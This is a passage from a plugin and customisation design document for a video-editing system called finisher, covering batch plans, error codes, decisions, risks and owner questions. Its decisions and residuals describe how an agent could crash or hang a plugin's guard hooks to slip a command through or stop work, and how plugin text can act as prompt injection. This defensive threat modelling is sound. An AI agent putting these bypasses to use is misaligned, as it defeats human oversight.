| **8L Workflows and file commands** | `workflows` (§3.9) with their pins, `fileCommands` (§3.11), the `workflow` profile | 8C (`job.submit`, the first cold plugin kind), 8G (secrets, for `publish`), 8K (menus) | after 8C and 8G; not a v1 gate |

### 8.2 What the existing batches take on

| Batch | Adds, from this document |
|---|---|
| **6E** | **Plugin hooks fail closed** on every blocking event, with `onTimeout: allow` as the opt-out (owner decision of 2026-11-15 (§14 item 16); **built** by the 6E coordinator with the `PreRender` change, `f9d96ae2`/`fd8c6da9`; the manifest field rode host API 1.3 with `formatTemplates`). `formatTemplates` consumable (owner decision of 2026-11-15; a host API minor, taken at merge per Decision P3; 6E therefore edits `consumable()` too). Recommended with it: ship the four first-party templates as `@finisher/formats`, with its `BUNDLED_PLUGINS` row (§14 question 2); 6E then also ships §4.4's bundled-name step for templates, because its own default pick names templates bare and 8I's resolver does not exist yet |
| **8C** | nothing that makes it wait. Its artifact kinds expose the mark projections overlays read, and its cold plugin kind is the one §3.11 reuses. *Adoption task, once 8I is in:* analyzers declare `settings` (language, model choice) in place of the configuration pl §8 gives them. *Arch D47 (2026-11-19):* publisher-qualified analysis artifact kinds in place of the closed `ArtifactKind` (§3.3) |
| **8D** | `duckingRules` as content. *Adoption task, once 8K is in:* scene and beat overlays declared (rendered by sub-project 9) |
| **8G** | nothing that makes it wait (pl §1.5 lets it run beside 8C). Approvals of kind `plugin` (agent §7.3) for paid calls are its own. *Adoption tasks:* `defaults.provider.<modality>` (§4.5) once 8I is in; the Generate pane as the first real declarative pane once 8K is in |
| **8H** | `slots`, `slot.set` and `slot.remove` with their own model version (§3.7); the plan for effect ABI 2 (§3.3); `editPresets` for effect chains. *Arch D47, D48 (2026-11-19):* the plan publishes the stage ABI as the one effect ABI in place of ABI 1 and ABI 2, and designs pack transitions (params, a two-input ABI) (§3.3) |
| **7G** (*arch D54, 2026-11-19*) | the command registry with stable ids and aliases; whether pack content resolves `fin` command names through them, and the mapping of registry names to MCP and model tool-name grammars (§3.2) |
| **U2 stage 1** (*arch D47, 2026-11-19*; sp4 §4.9.5) | masks as a list per item and the generator item kind, where they can ride its model bump; otherwise each takes its own additive step (§2.2, §3.3) |
| **Sub-project 9** | everything in §5.11 |
| **Sub-project 10** | `qaProfiles`, `rubrics` as `@finisher/review` |
| **Sub-project 11** | publishing the SDKs and the handbook; template and profile packs; the signed first-party registry (pl §20 decision 7) |

**No existing batch gains a dependency.** Pl §1.5's graph stands: every item marked *adoption* is a follow-up task in whichever of the two batches lands second, so 8C–8H never wait for 8I or 8K, and 8G may still run beside 8C. Until an adoption task is done, the batch ships as pl designs it.

*Arch D52 (2026-11-19):* the batch order of §8.1 is unchanged by the 2026-11-19 decisions.

### 8.3 What can be built now, on 8B, with no desktop shell

1. **P0**: three CI gates. Small, and it stops the contract from eroding while 8C–8H are built.
2. **8J**: packs that contribute roles and saved prompts, and the bundled ones moved into a pack. The consumers exist (7B).
3. **8I**: the whole customisation model. It needs only files, `control.db` and the plugin rows.
4. **6E's `formatTemplates`** (already decided).
5. **Spike S-UI1** in a browser and on the pinned Electron shell (D10 is final, 2026-11-18, Gitea #197); it is required before sub-project 9's design (arch §24).
6. **8K's server half** as soon as 8I is in: every surface but pixels, tested through the console.

P0, 8J and 8I touch `agent/`, a new `customise/` and `fin-plugin-api`'s manifest and `consumable()` table. **6E, 8C and 8G edit that table too** (`formatTemplates`, `analyzers`, `providers`). Their plans must serialise the commits that edit it, and each takes its host API minor at merge (Decision P3).

---

## 9. Error codes (new)

Classes and exits follow pl §13 and agent §15; exact exits are fixed by each plan. **Decided (owner, 2026-11-19; arch D51):** these codes join the one generated catalogue in contracts, each with typed details; that catalogue is the single source for `fin`, the console and clients. Not built. **Design (2026-11-23, #323):** the catalogue's source is `fin-errors`' per-feature rows (arch §19; these codes are `crates/fin-errors/src/codes/plugins.rs` and `registry.rs`), each with its class and its details type, exported into `@finisher/contracts`; a plugin's own code is not a row: it becomes `PLUGIN_COMMAND_FAILED` (pl §11).

| Code | When |
|---|---|
| `NAME_UNQUALIFIED {kind, name, candidates}` | a short name has no alias, and no `@local`, trusted-project, kernel or bundled definition; the candidates are installed plugins' qualified ids (§4.4) |
| `NAME_UNQUALIFIED {kind, reason: noDefault}` | a command that needs a definition was given no name and no default resolves, for instance `fin render` with `@finisher/formats` disabled (§2.5) |
| `PROVIDER_AMBIGUOUS {capability, candidates}` | several providers, no default, no bundled one (§4.5) |
| `ARTIFACT_MISSING {items, recipe}` | an effect ABI 2 input in `artifact` mode has no data on this machine (§3.3) |
| `CUSTOMISE_KEY_UNKNOWN`, `CUSTOMISE_LOCKED {by: managed}`, `CUSTOMISE_NOT_PROJECT_SETTABLE` | `customise.set` (§4.3, §4.8) |
| `PROFILE_UNKNOWN`, `PLUGIN_NOT_ENABLED_FOR_PROJECT` | §4.6, §4.7 |
| `PROFILE_CHANGED {id}`, `WORKFLOW_CHANGED {id}`, `CUSTOMISE_EDITED {layer, keys}` | status warnings, not errors (§4.7, §3.9, §4.2) |
| `gateContentChanged {id}` | a refusal reason of the `auto` merge policy: pinned gating content differs (§4.7) |
| `SLOT_UNKNOWN`, `SLOT_INVALID {problems}`, `SLOT_TOO_LARGE` | `slot.set` (§3.7) |
| `UI_SURFACE_UNKNOWN`, `UI_STATE_INVALID {problems}`, `UI_RATE_LIMITED {retryAfterMs}` | §5.4, §6.4 |
| `PANEL_INSTANCE_ENDED`, `PANEL_METHOD_NOT_DECLARED {method}` | §5.9 |
| `WORKFLOW_UNKNOWN`, `WORKFLOW_STEP_FAILED {step, code}`, `WORKFLOW_NOT_ENABLED` | §3.9 |

Warnings added to `InstallPlan.warnings` (pl §5.4): `previewApi {kinds}`, `changesDefaults {keys}` (a pack with `suggestions` or `profiles`), `blockingHooks {handlers}` (each handler that can block, with its failure policy, §4.6), `projectSettable {keys}` (the plugin settings a project file may set, §3.12), `addsAgentContext {events}` (§6.3), `panelEgress {panels}` (high risk, §5.8), `machineLocalEffect {kinds}` (effect ABI 2 `artifact` mode, §3.3), `lowContrast {theme, roles}`. A pack role's `tools.allow`, `models`, `budget` and `spawn` are printed with the plan (§3.2).

---

## 10. Decisions taken here

| # | Decision | Why | Section |
|---|---|---|---|
| P1 | Parity is defined per contribution point and written in one catalogue | "first-class" is otherwise unfalsifiable | §2.1, §3 |
| P2 | Source may change trust, never capability; the list of source differences is closed | the differences that exist are all provenance; any other would be a private door | §2.3 |
| P3 | Host API minors are taken at merge, in landing order; no batch reserves one | 6E and 8C both need "the next minor" | §3.14 |
| P4 | The kernel is what must be identical everywhere or decides trust; primitive ops are its one visible exception to parity | gives D24 a reason that also covers eval, the mixer, auth and the shell | §2.2 |
| P5 | Parity gaps are recorded as debts with owners (G1–G7), not as exceptions | honest about what a third party cannot do today | §2.6 |
| C1 | Customisation resolves at use and the result is copied or pinned; no layer is read by eval, replay or sync | a project must mean the same on a machine with other plugins and settings; matches styles, fonts, templates and ducking as built or planned. One stated exception: effect ABI 2 `artifact` inputs (§3.3) | §4.1 |
| C2 | A person's own content is a content pack (`@local/user`, `@local/workspace`) | every contribution kind becomes user-definable with one schema and one validator | §4.2 |
| C3 | Installing or enabling a plugin never changes existing behaviour; defaults, bindings and themes change only by a person's value or profile | removes install-order effects and a class of hijacks | §4.5 |
| C4 | Three precedence classes: values (strongest layer wins), names (qualified, never overridden), authority (restrictive wins) | one order cannot serve presets and permissions alike; class A keeps pl principle 8 | §4.3 |
| C5 | Layer order `kernel < bundled < plugin < workspace < user < project < local`, with `managed` as a ceiling | the owner's order in the middle; `managed` cannot be overridden, as built (agent §7.2); `local` strongest is a new choice that follows the order the rule layers are listed in and differs from arch §8.3's wording (§14 question 13) | §4.2 |
| C6 | The op-log pins are the only lockfile; per-project enablement is local and an intersection; the project file recommends and narrows only | separates "what the project needs to be valid" from "what is offered here" | §4.6 |
| C7 | Extension slots return, as generic kernel ops over pinned schemas | plugins need a place for typed project data; D24 is kept because the ops are generic | §3.7 |
| C8 | An installed plugin's definition has no short name unless a person aliases it; short names resolve to a person's aliases and definitions, then a profile the person switched on, then a trusted project's, then the kernel's and bundled ones | otherwise installing a pack could change what `editor` or `bold` means, or break it; and a project must not take over a name the person aliased or defined | §4.4 |
| C9 | A project file and a profile hide commands, UI and content, never hooks; a profile named by a project file is limited to `projectSettable` values; an enabled plugin that cannot run (crash-looped, revoked, an unreadable manifest) fails closed on blocking-before events; a plugin handler on a blocking event fails closed on any failure unless it declares `onTimeout: allow` (owner decision of 2026-11-15 (§14 item 16)) | switching a guard off is a widening: a travelling file must not do it, and neither may a crash an agent can cause; a guard that cannot fail closed is not a guard | §4.6, §4.7, §3.6 |
| C10 | Profiles, keymaps, workflows, QA profiles and suggestions never auto-update; active or enabled ones are pinned by content hash; a policy that gates an unattended action pins the content it gated on, and identifies a role by the `{id, sha256}` a person recorded, never by a short name or a literal id in host code | otherwise an update changes behaviour a person switched on, with no plan shown | §4.7 |
| C11 | No trust record for person layers; edits outside the human-only RPC are surfaced, not blocked | a hash in the same server data protects nothing where the sandbox is not enforced and is not needed where it is; one rule for every person-layer file (subject to §14 question 14) | §4.2 |
| U1 | The server owns UI contributions; clients render the kinds they support | one contract for desktop, web, console and later mobile; testable before a shell | §5.1 |
| U2 | Declarative surfaces first; sandboxed iframes for the rest; no plugin code in the client's context | keeps the editor fast and unforgeable whatever is installed | §5.1 |
| U3 | A panel has an opaque origin, no remote code, no network path the client has not closed (CSP for loads, the shell's navigation hook or the parent's `frame-src` for navigation; otherwise it counts as egress), and reaches the host only through a port whose every call is viewer ∩ grants ∩ declared `uses`; its writes are confirmed by the host | no ambient authority; registry rules cannot be bypassed by loading code at run time; CSP alone does not stop a frame navigating itself | §5.8, §5.9 |
| U4 | Surfaces act only through the plugin's own commands or the client's ordinary ops | "plugins propose; fin-core decides" holds for UI | §5.1 |
| U5 | `fin` gets no UI surface | D16; keeps plugin UI text out of models | §5.10 |
| U-P | Bundled plugins build feature UI from the public surfaces only | the UI half of parity (subject to §14 question 6) | §5.2 |
| S1 | Plugin output reaching a model is labelled, scrubbed and capped (M1–M3); content a plugin wrote into the project or an artifact is attributed on record, not inline; hook context is escaped entries labelled per hook (M1a); person-approved agent-facing content is the one text that is instruction by design; a default `ask` in a layer that binds every `agent` principal covers calls to plugins that can send data out (M5) | the injected-agent threat ranks first; plugins multiply its channels | §6.3 |
| S2 | Triggered workflows are human-enabled, run under a server-minted `agent` credential bounded by the enabler's rights, and write only to a new branch | D14's model for unattended edits; an `agent` principal already meets rules, hooks and `APPROVAL_REQUIRED` as built, so those apply unchanged; what is added is a credential maker and a scope (§11) | §3.9 |
| S3 | A surface's writing command is confirmed by the host, for panes as for panels | labels and arguments are the plugin's and people are exempt from rules | §5.4, §5.9 |
| S4 | **Owner decision (2026-11-15):** plugin hooks on every blocking event fail closed on a crash, a hang or a bad reply, with a typed error and fix text; an advisory handler opts out with `onTimeout: allow`. **Built** (`f9d96ae2`, `fd8c6da9`) | a guard that fails open is not a guard: an agent could make a plugin's `PreCommand` handler fail and get its command through. Reverses 7F Decision 3's allow-by-default for plugin hooks | §3.6, §4.6 |
| arch D38 | **Owner decision (2026-11-19):** layers, trust and grants are per server, which in the hosted cloud is per org; no org layer | the cloud runs one `finisherd` per org and the open core has no tenant dimension | §4.2, §6.1 |
| arch D39 | **Owner decision (2026-11-19):** a host-API feature id per catalogue row; manifests require features, hosts announce theirs; majors for removals; a model bump forces no host-API bump. **Built** with #300 (2026-11-21: `requires`, `PluginContext.features`, host API frozen at 1.6.0) | one linear number cannot name a contract | §3.1, §3.14, §7.5 |
| arch D45 | **Owner decision (2026-11-19):** the public Rust API is a curated, named re-export of `fin-core` types under a gate; the host upcasts an older plugin's ops | the one-major-back promise must hold for writes, without a downcaster or a second model | §3.14, §7.1, §7.5 |
| arch D46 | **Owner decision (2026-11-19):** the plugin protocol has its own version; files, model folders and runtimes are named handles | the worker envelope and host paths are not a public contract | §2.1, §7.1 |
| arch D47 | **Owner decision (2026-11-19):** primitive ops stay kernel; artifact kinds, transitions, masks and generator items are open vocabularies | a pack can add members of these as a bundled feature can | §2.2, §2.6, §3.3 |
| arch D48 | **Owner decision (2026-11-19):** the stage ABI the built-ins use is the one public effect ABI; caption presets and safe zones are copied into the record when applied | one ABI to keep forever; a release must not move existing captions | §2.5, §2.6, §3.3, §4.1 |
| arch D50 | **Owner decision (2026-11-19):** a `ClientContext` (selection, playhead, visible range) on agent prompts; whether plugin surfaces receive it is open | surfaces already read selection and playhead in the client | §5.4 |
| arch D52 | **Owner decision (2026-11-19):** Claude Code and Codex are local-only providers; the cloud's provider is the built-in loop behind `ModelGateway` | the hosted cloud cannot run the user's CLIs | §2.6 |
| arch D53 | **Owner decision (2026-11-19):** plugin data keyed by plugin + project + subject or session; handlers gate on scopes | a hash of rights is not who the data belongs to | §6.1 |
| arch D54 | **Owner decision (2026-11-19):** the command registry is `fin`'s contract: stable ids, aliases with a deprecation window, a gate on a rename without an alias (7G) | a rename must not break installed packs | §3.2 |

---

## 11. Amendments this document asks of earlier ones

Applied only as each batch lands, except the two pointers marked *now*.

- **Arch §14** (*now*): a pointer to this document for the principle, the catalogue, customisation and UI surfaces.
- **Arch §8.3** "Layered settings: `managed` > `project` > `user` > `local`": replaced by §4.2–4.3 when 8I lands (three classes; the built rule order for values; `managed` a ceiling).
- **Arch §14.2**: the table gains settings, profiles, keymaps, themes, layouts, workflows and file commands; "external tools" is read as `commands` (§3.2).
- **Arch §17**: the left rail's feature entries become contributions (§5.2).
- **Pl §1.2** (UI is sub-project 9's): the contract and the server half move to 8K; rendering stays with sub-project 9.
- **Pl §1.3 and §4.2**: `slots` is un-cut (8H); `importers` is replaced by `fileCommands` (8L); the table gains `settings`, `profiles`, `workflows`, `fileCommands` and the `ui.*` keys.
- **Pl §3.4, §3.6**: "takes the next minor" is read per Decision P3.
- **Agent §6.2, §6.4**: bundled roles and prompts become `@finisher/agents` (8J); the saved-prompt clash order follows §14 question 4.

**Changes to as-built behaviour**, each needing the owner's acceptance with the batch that makes it:

| As built | Change | Batch | Section |
|---|---|---|---|
| 7B: an invalid bundled role file fails the server's start with `ROLE_INVALID` (agent §6.2) | bundled roles come from a pack verified by the bundled hash list; a pack's invalid role is refused at install validation | 8J | §3.2 |
| 7B: the default rules (`default.plugin-install` and three more) are written in each bundled role file (agent §6.2) | they become a server layer every role inherits | 8J | §3.2 |
| 7B: saved-prompt clash order settings over project over bundle (agent §6.4) | **unchanged** (question 4, (a)); project over settings only if it is answered (b) | — | §4.4 |
| 7F: hook context was one `<hook-context>` block with nothing escaped, following the person's own message at a run's start or steered in; only control characters were stripped | **Built** (`dc79f6cb`): a fixed host line, then one escaped entry per hook labelled with its source and event; context text and block reasons path-scrubbed (M1a points 1 to 4). **Still to do:** a handed-back block is never resent as the person's (point 5) | built; point 5: 8J | §6.3 |
| 8B, 7F: hook rows came only from enabled, active plugins, so a crash loop removed a plugin's hooks | **Built** (`dc79f6cb`): an enabled plugin that is `crashLoop` or `revoked`, or whose manifest cannot be read, fails closed on blocking-before events until a person acts (agent §27.4a). A missing store folder keeps a guarding plugin enabled and failing closed (`storeMissing`; 7F Task 15). **Still to do:** a registry revocation keeps guards the same way once rows record who disabled them | built; the rest: 8I | §4.6 |
| 7B: the `auto` merge gate, verdict attribution and the critic's branch rule compare the session's role string with `"critic"`; `autoMerge.roles` holds role names (`agent/auto-merge.ts`, `outcomes.ts`, `credentials.ts`, `runtime.ts`; `reviews/policy.ts`) | sessions store the role's qualified id; `critic: true` is a property a role declares, carrying the branch rule and the attribution; the gate compares with the `critics: [{id, sha256}]` a person recorded in the policy and needs the flag too; `autoMerge.roles` holds qualified ids; branch names and the session author keep the local name | 8J (the policy's record: sub-project 10) | §3.2, §4.7 |
| 7F Decision 3: a plugin handler's failure follows the event's default (`allow`, except `PreMerge`); `HookContribution` has no `onTimeout` (`fin-plugin-api` `manifest/contributes.rs`, `hooks/engine.ts`) | **decided by the owner, 2026-11-15:** plugin hooks on every blocking event fail closed on a crash, a hang or a bad reply, with a typed error and fix text; `onTimeout: allow` in the manifest entry opts an advisory handler out (host API 1.3); each handler's policy is shown in the install plan | **built** by the 6E coordinator with the `PreRender` change (`f9d96ae2`, `fd8c6da9`); the install plan's per-handler policy is 8J's | §3.6, §4.6 |
| 8B: a command's `data` returns up to 1 MiB to every caller, not path-scrubbed (pl §3.8). A plugin's error is already safe (`fix` dropped for `agent` and `mcp` callers, the rest scrubbed) | `data` scrubbed (M2) and capped at 256 KiB (M3) for `agent` and `mcp` callers | 8J | §6.3 |
| 8B: `plugin.commands` filters by what the caller may run (pl §3.8) | also by per-project enablement | 8I | §4.6 |
| 8B: `finisherd --plugin-dir` takes one code plugin and refuses content packs (pl §5.5 as built) | content packs accepted; the flag may repeat | 8I | §7.2 |
| 7B: no default rule covers plugin commands; `plugin:**` is allowed within scopes (agent §7.2) | `default.plugin-egress` asks for agent calls to non-bundled plugins holding `net` or `secrets`, if question 10 is answered (a). `RuleLayer` gains `default`, which binds every `agent` principal, session-less ones included (the `role` layer does not reach those today) | 8J | §6.3 |
| 8A, 8B: `validate` accepts any command and property name the grammar allows (pl §24.4 residual) | names are token-checked, so a manifest accepted today may be refused | 8J | §6.3 |
| 7A: a session row names its role (agent §6.2) | it also records the role's and prompt's qualified id and content hash; the journal is unchanged | 8J | §4.1 |
| 8A: `validate` refuses reserved publishers outside bundled sources (pl §4.1) | a fourth source class `local` admits `@local/user` and `@local/workspace`; a bundled source may no longer use `@local` (it may today: `local` is one of the reserved scopes bundled sources are let through for) | 8I | §2.3 |
| Arch §8.3 writes `managed > project > user > local`; the built rule layers are listed `managed > local > project > user`, as a tie-break | values put `local` strongest, if question 13 is answered (a); arch §8.3's line is rewritten either way, since it matches nothing built | 8I | §4.2 |
| 7B: `project_trust` holds `rulesHash`, `hooksHash` and `promptsHash` (agent §9.4) | it gains `customiseHash`; `finisherd project trust` also shows the customise file, the profile it names expanded, and the plugin settings it sets | 8I | §4.6 |
| Sub-project 10 (not built): the QA gate and critic that the `auto` merge policy waits for (agent §6.5) | the policy pins the QA profile and rubric set it gated on (a requirement, not a change) | sub-project 10 | §4.7 |
| 8A: only skills, prompts, roles and rubrics are exempt from automatic updates (`ContributionKind::agent_facing`, pl §5.3) | profiles, keymaps, suggestions, workflows and QA profiles join them as behaviour-changing content | 8I (workflows: 8L; QA profiles: sub-project 10) | §4.7, §3.9 |
| 7F: the only server-minted agent credentials are a hook's `fin` credential (maker `local:hooks`, agent §9.2); `draft` holds no `jobs.submit` | a second maker, `local:automation`, mints a triggered workflow's run credential, with `jobs.submit` for the kinds it names | 8L | §3.9 |
| Pl §11: `BUNDLED_PLUGINS` holds `finisher/captions-basic` | a row per new bundled pack, in the batch that adds it | 6E, 8J, sub-projects 9 and 10 | §2.5 |
| `fin-plugin-api` `contribution::FEATURES` keys kinds and one field by minor; `MODEL_SCHEMAS` gives each model schema a minor | a feature id per catalogue row, required by manifests and announced by hosts; a model bump takes no host-API step (arch D39) | built with #300 (`fin-plugin-api` `features.rs`) | §3.1, §3.14 |
| `fin-node` `plugin_calls.rs`: a plugin's ops are accepted at the host's schema or an older one whose steps up are identities, else `PLUGIN_TX_INVALID`; `fin-plugin-sdk` re-exports `fin_core` whole | the host upcasts an older plugin's ops through a client-op upcaster table; a curated, named re-export under a gate (arch D45) | arch D45's plan | §3.14, §7.1 |
| The plugin protocol is the `fin-jobs` envelope; `PluginDirs` and `OnnxRuntime.lib` are absolute host paths | the plugin protocol has its own version; named handles the host resolves (arch D46) | built with #312 (2026-11-22; the `in`/`out`, `model:` and `runtime:` roots with 8C, #440) | §2.1, §7.1 |
| `ArtifactKind` and `TransitionKind` are closed enums; an item holds one optional `mask`; no generator item | publisher-qualified artifact kinds; transitions with params; a mask list; a generator item kind (arch D47) | artifact kinds built with #313 (2026-11-22; serving a pack's kinds with 8C Task 16); the generator item kind and transition kind names with params in model v9 (#314; using a pack's, 8H); the mask list its own additive step | §2.2, §3.3 |
| Captions name `fin-core`'s `preset:<name>` styles and styles name safe zones, read at eval | presets and safe zones copied into the record when applied (arch D48) | arch D48's plan | §2.5, §4.1 |
| `pluginData` is keyed by the authority key (`plugins/host/authority.ts`) | keyed by plugin + project + subject or session (arch D53) | built with #310 (`plugins/host/plugin-data.ts`) | §6.1 |
- **Pl §3.4, §3.9 and §10.4, media §5.1** (arch D46–D48, 2026-11-19): the plugin protocol's own version and handles, the open transition and mask vocabularies, and the stage ABI as the one public effect ABI.
- **6E plan**, owner question 6: answered (b) by the owner on 2026-11-15; the plan's own record of that answer is its author's to make.

---

## 12. Contradictions and gaps found in earlier documents

1. **Layer order.** Arch §8.3 says `managed > project > user > local`. As built, command rules use `managed > local > project > user > role` (owner decision of 2026-11-08, 7B Decision 4; `agent/rules.ts`): every rule combines (deny, then ask, then allow) and the order breaks ties and gates trust. Hooks run `managed, user, project, local, plugin` (agent §9.1), which is a sequence, not a precedence. Saved prompts resolve settings over project over bundle (agent §6.4), by name. The owner's order for customisation, bundled < plugin < workspace < user < project, agrees with the rule layers. So arch §8.3's line matches nothing built; where `local` sits for values is still a choice, since the rule order is a tie-break (§14 question 13); and the saved-prompt order is about names, not values, and stays (§4.4, §14 question 4).
2. **"Workspace" is undefined** as a configuration layer anywhere. `workspace/` is the agents' artifact folder (D22), which is unrelated (it is `<project>/workspace/<session>`, so the folders do not overlap, but the shared word invites confusion). §4.2 defines the layer; §14 question 3 asks, and offers another name.
3. **"External tools"** (arch §14.2, Agent row) has no manifest key in pl §4.2. §3.2 reads it as `commands`.
4. **"Export presets" and "edit-style presets"** are named in arch §14.2 and pl §4.2 and defined nowhere; media §9.2 defines only format templates. §3.5 sketches both.
5. **Host API minors are promised twice**: `job.submit` "takes the next minor" (pl §3.6, §24.4) and 6E's `formatTemplates` is a minor bump. Decision P3.
6. **Stale schema numbers.** Pl §19 Decision 30 ends "ships with the schema-5 plugins format" where pl §3.9 and §10.4 say version 7; an earlier sub-project 8 owner-decision line said mattes are "schema version 3". Both name a number that has since moved. Under the owner's bump-per-change rule the text should name the change ("the pins-and-mattes bump") and leave the number to the merge.
7. **Pl §7.4's profile list** omits `hook`, which 7F built (agent §27).
8. **Pl §5.5** says developer mode loads "one unpacked plugin" and, as built, refuses content packs; a content-only dev loop therefore does not exist. §7.2 adds it.
9. **Arch §17's "Plugins" rail entry** and pl §1.2 imply a plugin browser, but nothing says where plugin *feature* UI goes. §5.2.
10. **The beautifier port** (`archive/beautifier/PORT.md` §1) assumes a bundled plugin whose WGSL effect reads analyzer output as textures. Pl §10.4's ABI cannot express that, and "owner to confirm" there is still open. §3.3 (ABI 2) and §14 question 9.
11. **Pl §24.4's open owner question** (an empty transaction from a command is `INVALID_OP`, not a no-op) matters more once workflows chain commands: a step that finds nothing to do should not fail the run. **Decided (owner, 2026-11-18; Gitea #195):** a no-op (pl §24.4).
12. **Two defects in built code**, found by the third review while checking this document's claims, not in any document: hook context is framed without escaping and rides on the person's own message (`agent/hook-context.ts`), and a crash loop removes a plugin's guard hooks (`plugins/host/hooks.ts`, `crash-loop.ts`). Both are fixed (commits `52989a2e` and `b33e854f`, on the integration branch at `dc79f6cb`; agent §27.4a); §4.6, §6.3 and §6.5 describe what is now built and what is still open after it.

---

## 13. Risks and residuals

| Risk | Mitigation |
|---|---|
| **The declarative vocabulary is too weak**, and bundled features push for private UI | Decision U-P makes that pressure improve the public vocabulary; panels are the release valve; the Generate pane (8G) is the early test |
| **Seven layers are too many to reason about** | provenance on every value (§4.8); most installs use two (`bundled`, `user`); `workspace` and `project` files exist only when someone writes one |
| **Scope growth**: this document adds four batches to a sub-project with six unbuilt ones | P0, 8J and 8I are small and independent of 8C–8H; 8K's server half is bounded by the closed vocabulary; 8L and effect ABI 2 are explicitly not v1 gates |
| **The pinned Electron fails S-UI1 or invalidates the panel contract** (D10 is final, 2026-11-18) | the contract uses only web standards; spike S-UI1 runs on the pinned Electron and the web client before sub-project 9's design |
| **Opaque-origin and CSP details differ between engines** | S-UI1; panels are `preview` until it passes on the pinned Electron |
| **Slots bloat projects or become a second, untyped model** | size caps; schema subset; opaque to eval; pinned schemas |
| **Dogfooding slows first-party features** | the kernel list (§2.2) is where speed is allowed to win; everything else pays the public-contract cost once, in the batch that builds it |
| **Host confirmations on every write from a surface annoy**, bundled features included | one "let this plugin's surfaces edit this project" choice per plugin and project; the alternative is plugin-labelled buttons that edit as the person, unasked |
| **A default `ask` on egress-capable plugins annoys** | it is one remembered allow per project and plugin command; bundled plugins are exempt (a listed source difference, §2.3) |
| **Plugin short names are missed**: people must type qualified ids or set aliases | install plans offer aliases; `customise.names` lists what a short name could mean; the alternative let installs change meanings (C8) |

**Residuals.**
- Parity gaps G1 (real-time audio), G2 (agent providers) and G7 (embedders) remain after v1.
- Before 7C's `plugin` profile is `READY` on an OS, everything here inherits pl §3.1's residual: code plugins run unconfined there.
- A `user` layer per person does not exist until a server distinguishes people.
- A panel's memory and CPU are bounded only by the engine and by teardown; there is no per-panel quota.
- Plugin hook `context` remains a channel by which an approved plugin can put text in front of a model, as a steer; M1 labels it and the install plan names it, nothing removes it.
- Panel files, like every file in the store, are verified at install and not re-hashed before use (pl §24.4).
- Effect ABI 2's `artifact` mode gives up "the same picture everywhere" for the items that use it (§3.3).
- A panel in a client that cannot confine frame navigation is as trusted as a plugin with `net` to any address, and can show a remote page inside the host's chrome; it loads there only with `panelEgress` accepted, and the plan says so.
- Where 7C's profiles are not enforced, every person-layer file (`customise` values, `@local` packs, and the `control.db` that holds pins and choices) can be rewritten by any process running as the user, as the `user` layer's rules and hooks already can (cp §4.6). This document surfaces such edits by a careless writer; a deliberate one can rewrite the record as well, and nothing here stops either.
- With the owner decision of 2026-11-15 (§14 item 16) built (§4.6 part 2), a plugin handler that stalls or crashes blocks what it covers, people's prompts, merges and renders included, unless its manifest declares `onTimeout: allow` (which never loosens `PreMerge` or `PreRender`); installed plugins whose manifests predate the field fail closed.
- Fail-closed guards give an agent a way to stop work: crash-looping a plugin (or, on an unconfined host, corrupting its manifest) blocks what its blocking-before handlers cover, people's prompts, merges and renders included, in every project the plugin receives events from, until a person acts (§4.6, §6.5).
- A registry revocation still lifts a plugin's guards as a person's disable does, until rows record who disabled them (§4.6 part 3). A missing store folder no longer does (§6.5).
- Text a plugin wrote into the project (caption or marker text in a transaction it returned) or into an artifact (a third-party analyzer's transcript) reaches an agent through `fin view` and transcript reads with no inline label; its provenance is on record (`Tx.via`, the artifact's analyzer id).
- An agent can cause an enabled, triggered workflow to run by causing its event; the run has the enabler's rights, does only what the person enabled, and writes to its own new branch (§3.9).
- A content pack's `ui.keybindings` and `ui.menus` may change in an automatic update: bindings can move among free chords and menu entries among the pack's own commands and shell actions, with no plan shown. Destructive actions keep their confirmations, and a taken chord still cannot be displaced.
- A hook handler holding `net` sees its events' payloads; M5 does not reach it.
- This document measures nothing; every number in §6.4 is a starting value.

---

## 14. Owner questions

Each has a recommendation (a) and alternatives. Item 16 was decided by the owner on 2026-11-15. Questions 1 to 15 were decided by the owner on 2026-11-18 (Gitea #150) and are recorded in §14.0; the original options below are kept as the record. The owner adopted an independent second review of this section (Claude Fable 5.2, read-only, against the built code) for every question, together with the seven design additions in §14.0's second table. Those additions are design work for the next revision, tracked on Gitea #151. Where an answer changes this document's body, the next revision rewrites the section it names; until then §14.0 wins over the body.

### 14.0 Decided (owner, 2026-11-18; Gitea #150)

| # | Decision |
|---|---|
| 1 | (a), amended. §2.2's kernel is the boundary. G1 (real-time audio effects) and G2 (agent providers) each get a named batch, not "after v1". The in-process agent adapter is shaped now as a message-passing seam, so moving it out of process later is not a rewrite. No public adapter protocol is frozen while 7E is still changing the adapter. |
| 2 | Dogfood now, built features included (arch D37). `@finisher/formats` ships with 8J and 8I, beside `@finisher/agents`, although the four templates are already compiled into `fin-media` and consumable at host API 1.3. Rail entries and the default theme, keymap and layout become packs in sub-project 9. |
| 3 | (a). The layer is this server's shared defaults, below `user`, and is called **`server`** in files, RPCs and UI. A trust-gated **`folder`** layer, for a folder of projects on a NAS share, is reserved between `user` and `project` in the order now and is not built in v1, so adding it later reorders nothing. |
| 4 | (a), as built: a person's names win over a trusted project's, for every kind (§4.4). |
| 5 | (a). Extension slots are in v1, built with 8H, as their own model change taking the next free version. |
| 6 | (a), strict, and enforced. §2.4 gate 3 extends to the client: no bundled plugin id appears in client code. The kernel UI list in §5.2 is closed, and the kernel UI exposes its actions and overlay points to plugins. |
| 7 | (a), strengthened. Spike S-UI1 (Gitea #244) is pass/fail for sandboxed panels on the chosen shell (Electron, arch D10); panels ship as `preview` only if it passes. If confinement fails on the web client, panels are desktop-only there, by a stated per-client capability. |
| 8 | Split. File commands (importers, exporters, publish targets) are a v1 feature, built after 8C and 8G. Workflows stay designed and post-v1. 8L is planned as two batches. |
| 9 | (a) in substance, with one model concept: a **derived asset** with a recipe and a storage policy, `project` (travels, exact) or `machineLocal` (regenerated, within tolerance, export refused when missing). Effect inputs always bind an asset id; missing-data preflight is uniform; a person may "bake" a `machineLocal` asset into a `project` one to share it. The same concept serves mattes, crop paths and later background removal. Planned with 8H; the beautifier ships as a bundled plugin on the public ABI. |
| 10 | (a), with the answer at install. The install plan carries a per-plugin tick, "agents may call this plugin unasked". Without it, an agent's call to a non-bundled plugin command that holds `net` or `secrets` asks (M5); bundled plugins are pre-ticked, so §2.3's bundled exemption becomes a default value, not a source branch. |
